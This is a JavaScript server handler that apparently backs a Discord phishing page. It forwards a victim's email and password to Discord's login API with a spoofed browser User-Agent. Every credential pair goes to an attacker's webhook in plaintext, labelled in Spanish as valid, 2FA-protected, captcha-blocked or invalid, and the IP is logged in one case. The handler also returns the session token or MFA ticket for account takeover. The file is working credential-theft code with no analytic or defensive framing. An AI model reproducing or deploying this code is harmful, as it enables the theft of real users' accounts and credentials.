import { sendToWebhook } from './webhook.js';

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { email, password } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

  try {
    const response = await fetch('https://discord.com/api/v9/auth/login', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Origin': 'https://discord.com'
      },
      body: JSON.stringify({ login: email, password: password, undelete: false })
    });

    const data = await response.json();

    if (response.status === 200 && data.token) {
      await sendToWebhook({ fields: [
        { name: 'Estado', value: '✅ Válidas (sin 2FA)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'IP', value: ip, inline: true }
      ]});
      return res.status(200).json({ token: data.token });
    }

    if (response.status === 200 && data.mfa) {
      await sendToWebhook({ fields: [
        { name: 'Estado', value: '🔐 Válidas (con 2FA)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
      ]});
      return res.status(200).json({ mfa: true, ticket: data.ticket });
    }

    if (response.status === 400 && data.captcha_key) {
      await sendToWebhook({ fields: [
        { name: 'Estado', value: '⚠️ Probablemente válidas (Captcha)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
      ]});
      return res.status(400).json({ captcha_key: data.captcha_key });
    }

    if (response.status === 401) {
      await sendToWebhook({ fields: [
        { name: 'Estado', value: '❌ Inválidas', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
      ]});
      return res.status(401).json({ error: 'invalid_credentials' });
    }

    return res.status(response.status).json(data);
  } catch (error) {
    return res.status(500).json({ error: 'server_error' });
  }
}
